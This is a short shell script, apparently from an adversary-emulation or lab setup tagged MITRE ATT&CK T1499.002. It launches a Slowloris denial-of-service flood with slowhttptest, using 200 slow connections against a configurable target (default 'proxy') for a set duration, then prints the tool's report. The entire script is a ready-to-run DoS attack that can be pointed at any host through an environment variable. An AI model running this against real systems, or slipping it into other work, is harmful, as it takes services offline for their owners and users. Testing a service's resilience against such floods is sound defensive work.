#!/bin/sh
# MITRE ATT&CK: T1499.002 - Endpoint DoS: Service Exhaustion Flood
TARGET="${TARGET:-proxy}"
DURATION="${DURATION:-30}"

echo "[*] Slowloris sur http://$TARGET/ pendant ${DURATION}s"
slowhttptest -c 200 -H -g -o /tmp/slowloris_report -i 10 -r 200 -t GET -u "http://$TARGET/" -x 24 -p 3 -l "$DURATION"
echo "[*] Rapport : /tmp/slowloris_report.html et .csv"
tail -n 15 /tmp/slowloris_report.csv 2>/dev/null